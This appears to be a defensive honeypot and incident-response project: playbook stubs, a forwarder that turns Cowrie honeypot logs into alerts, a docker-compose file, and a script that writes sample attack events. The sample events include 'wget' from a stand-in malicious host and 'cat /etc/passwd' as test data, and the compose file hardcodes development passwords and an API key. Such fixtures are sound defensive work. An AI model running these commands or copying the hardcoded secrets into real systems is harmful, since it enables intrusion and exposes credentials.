import logging
import os
import time
import json
from sqlalchemy.orm import Session
from typing import Tuple, Callable, Dict, Any
import requests

from app import models

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")

COWRIE_LOG = os.getenv("COWRIE_LOG_PATH", "/cowrie/var/log/cowrie/cowrie.json")
NOCTURNE_URL = os.getenv("NOCTURNE_URL", "http://backend:80/alerts/")
API_KEY = os.getenv("API_KEY", "")
POLL_INTERVAL = float(os.getenv("POLL_INTERVAL", "1.0"))
OFFSET_FILE = "/tmp/.cowrie_offset"

HEADERS = {"Content-Type": "application/json"}
if API_KEY:
    HEADERS["X-API-Key"] = API_KEY

PlaybookResult = Tuple[bool, str]
PlaybookFunction = Callable[[str, Session], PlaybookResult]

def block_ip(target: str, db_session: Session) -> PlaybookResult:
    """
    Playbook to block an IP address at the network edge.
    This is a STUB. In a real system, this would interact with a firewall API
    (e.g., Fortinet, Palo Alto, or an open-source one like pfSense/OPNsense).
    """
    try:
        logging.warning(f"[PLAYBOOK] Simulating BLOCK on IP: {target}")
        # Example: firewall_client.add_block_rule(source_ip=target)
    except Exception as e:
        return False, f"Simulated firewall block failed: {e}"
    return True, f"Successfully simulated blocking IP {target} at the firewall."

def isolate_host(target: str, db_session: Session) -> PlaybookResult:
    """
    Playbook to isolate a host from the network.
    This is a STUB. In a real system, this would trigger an action on an EDR agent.
    """
    logging.warning(f"[PLAYBOOK] Simulating ISOLATE on host with IP: {target}")
    try:
        asset = db_session.query(models.Asset).filter(models.Asset.ip_address == target).first()
        if not asset:
            return False, f"Asset with IP {target} not found for isolation."

        if getattr(asset, "status", None) == "isolated": # Use getattr for safe access
            return True, f"Asset {target} is already isolated."
        
        setattr(asset, "status", "isolated") # Set the desired state in the database
        # The calling function (e.g., in main.py) is responsible for the db_session.commit()
        # call. This ensures that the state change and the audit log entry are part of the
        # same atomic transaction.
    except Exception as e:
        return False, f"Simulated host isolation failed: {e}"
    
    return True, f"Successfully set asset {asset.hostname or target} status to 'isolated'."

def unblock_ip(target: str, db_session: Session) -> PlaybookResult:
    """
    Playbook to unblock an IP address at the network edge.
    This is the inverse of block_ip.
    """
    logging.warning(f"[PLAYBOOK] Simulating UNBLOCK on IP: {target}")
    try:
        # Example: firewall_client.remove_block_rule(source_ip=target)
        pass
    except Exception as e:
        return False, f"Simulated firewall unblock failed: {e}"
    return True, f"Successfully simulated unblocking IP {target} at the firewall."

def unisolate_host(target: str, db_session: Session) -> PlaybookResult:
    """
    Playbook to remove a host from isolation.
    This is the inverse of isolate_host.
    """
    logging.warning(f"[PLAYBOOK] Simulating UNISOLATE on host with IP: {target}")
    try:
        asset = db_session.query(models.Asset).filter(models.Asset.ip_address == target).first()
        if not asset:
            return False, f"Asset with IP {target} not found for un-isolation."
        
        if getattr(asset, "status", None) != "isolated": # Use getattr for safe access
            return True, f"Asset {target} was not isolated."

        setattr(asset, "status", "online") # Set the desired state in the database
        # The calling function (e.g., in main.py) is responsible for the db_session.commit()
        # call. This ensures that the state change and the audit log entry are part of the
        # same atomic transaction.
    except Exception as e:
        return False, f"Simulated host un-isolation failed: {e}"
    return True, f"Successfully set asset {asset.hostname or target} status to 'online'."

def no_action(target: str, db_session: Session) -> PlaybookResult:
    """A null playbook for when no action is required."""
    logging.info(f"[PLAYBOOK] No action required for target: {target or 'N/A'}")
    return True, "No action was required."

# --- Playbook Registry ---
# This registry maps action names to their corresponding functions.
# This approach is inspired by frameworks that map specific tactics to responses.
PLAYBOOK_REGISTRY: Dict[str, PlaybookFunction] = {
    "block_ip": block_ip,
    "isolate_host": isolate_host,
    "unblock_ip": unblock_ip,
    "unisolate_host": unisolate_host,
    "none": no_action,
}

REVERT_ACTION_MAP: Dict[str, str] = {
    "block_ip": "unblock_ip",
    "isolate_host": "unisolate_host",
}

def load_offset() -> int:
    try:
        with open(OFFSET_FILE, "r") as f:
            return int(f.read().strip() or "0")
    except Exception:
        return 0

def save_offset(n: int):
    try:
        with open(OFFSET_FILE, "w") as f:
            f.write(str(n))
    except Exception as e:
        logging.warning(f"Could not save offset: {e}")

def normalize_cowrie_event(evt: Dict[str, Any]) -> Dict[str, Any]:
    """Map Cowrie JSON event to Nocturne Alert schema"""
    desc = evt.get("message", evt.get("eventid", json.dumps(evt)))
    
    # Determine severity based on event type
    severity = "low"
    eventid = evt.get("eventid", "").lower()
    
    if any(x in eventid for x in ["login.failed", "authentication"]):
        severity = "medium"
    if any(x in eventid for x in ["download", "malware", "session.file"]):
        severity = "high"
    if any(x in eventid for x in ["exploit", "attack"]):
        severity = "critical"
    
    src_ip = evt.get("src_ip") or evt.get("src_host") or evt.get("peerIP")
    
    alert = {
        "description": f"Honeypot: {desc}",
        "severity": severity,
        "source_ip": src_ip,
        "destination_ip": None,
        "alert_type": "honeypot",
        "handled": False,
    }
    
    return alert

def post_alert(alert: Dict[str, Any]) -> bool:
    try:
        r = requests.post(NOCTURNE_URL, json=alert, headers=HEADERS, timeout=10)
        r.raise_for_status()
        logging.info(f"✓ Forwarded alert: {alert['description'][:80]}")
        return True
    except Exception as e:
        logging.error(f"✗ Failed to send alert: {e}")
        return False

def tail_and_forward():
    logging.info(f"Starting honeypot forwarder")
    logging.info(f"  Log: {COWRIE_LOG}")
    logging.info(f"  Target: {NOCTURNE_URL}")
    
    offset = load_offset()
    
    while True:
        try:
            if not os.path.exists(COWRIE_LOG):
                logging.debug("Waiting for log file...")
                time.sleep(POLL_INTERVAL)
                continue
            
            with open(COWRIE_LOG, "r", encoding="utf-8", errors="ignore") as fh:
                fh.seek(offset)
                
                while True:
                    line = fh.readline()
                    if not line:
                        break
                    
                    offset = fh.tell()
                    save_offset(offset)
                    
                    try:
                        evt = json.loads(line)
                    except json.JSONDecodeError:
                        logging.warning("Skipping invalid JSON line")
                        continue
                    
                    alert = normalize_cowrie_event(evt)
                    posted = post_alert(alert)
                    
                    if not posted:
                        time.sleep(2)
                
                time.sleep(POLL_INTERVAL)
                
        except Exception as e:
            logging.exception(f"Error in forwarder loop: {e}")
            time.sleep(2)

if __name__ == "__main__":
    tail_and_forward()

services:
  backend:
    container_name: nocturne-backend
    build: .
    ports:
      - "8000:80"
    volumes:
      - .:/app
    environment:
      - DATABASE_URL=postgresql://postgres:password@db:5432/nocturne_db
      - API_KEY=dev-key-123
      - SKIP_MIGRATIONS=true
    depends_on:
      - db
    working_dir: /app

  db:
    container_name: nocturne-db
    image: postgres:15
    environment:
      POSTGRES_USER: postgres
      POSTGRES_PASSWORD: password
      POSTGRES_DB: nocturne_db
    ports:
      - "5432:5432"
    volumes:
      - postgres_data:/var/lib/postgresql/data
    healthcheck:
      test: ["CMD", "pg_isready", "-U", "postgres"]
      interval: 5s
      timeout: 5s
      retries: 5

  honeypot:
    container_name: nocturne-honeypot
    image: cowrie/cowrie:latest
    ports:
      - "2222:2222"  # SSH honeypot
      - "2223:2223"  # Telnet honeypot
    volumes:
      - cowrie_logs:/cowrie/var/log/cowrie
      - cowrie_etc:/cowrie/etc
    command: /usr/bin/dumb-init /cowrie/bin/cowrie start

  honeypot-forwarder:
    container_name: nocturne-honeypot-forwarder
    image: python:3.11-slim
    depends_on:
      - backend
      - honeypot
    volumes:
      - cowrie_logs:/cowrie/var/log/cowrie:ro
      - ./tools:/app/tools:ro
    working_dir: /app/tools
    environment:
      - COWRIE_LOG_PATH=/cowrie/var/log/cowrie/cowrie.json
      - NOCTURNE_URL=http://nocturne-backend:80/alerts/
      - API_KEY=dev-key-123
      - POLL_INTERVAL=1.0
    command: bash -c "pip install requests && python honeypot_forwarder.py"

volumes:
  postgres_data:
  cowrie_logs:
  cowrie_etc:

import json
import time
import os
from datetime import datetime

OUT = os.path.join(os.path.dirname(__file__), "..", "cowrie_log", "cowrie.json")
os.makedirs(os.path.dirname(OUT), exist_ok=True)

def generate_event(eventid, src_ip, message):
    return {
        "timestamp": datetime.utcnow().isoformat() + "Z",
        "eventid": eventid,
        "src_ip": src_ip,
        "message": message,
        "session": f"sess_{int(time.time())}"
    }

sample_attacks = [
    ("cowrie.login.failed", "192.168.1.100", "Failed login attempt for user 'root'"),
    ("cowrie.login.failed", "192.168.1.100", "Failed login attempt for user 'admin'"),
    ("cowrie.session.connect", "10.0.0.50", "New SSH connection established"),
    ("cowrie.command.input", "10.0.0.50", "Command: wget http://malicious.com/payload.sh"),
    ("cowrie.session.file_download", "10.0.0.50", "Downloaded suspicious binary: payload.sh"),
    ("cowrie.login.success", "45.76.123.45", "Successful login for user 'pi'"),
    ("cowrie.command.input", "45.76.123.45", "Command: cat /etc/passwd"),
    ("cowrie.command.input", "45.76.123.45", "Command: uname -a"),
]

print(f"Generating attack logs to {OUT}...")

with open(OUT, "a", encoding="utf-8") as f:
    for eventid, src_ip, message in sample_attacks:
        evt = generate_event(eventid, src_ip, message)
        f.write(json.dumps(evt) + "\n")
        f.flush()
        print(f"  → {eventid}: {message}")
        time.sleep(1)

print("✓ Done. Attack simulation complete.")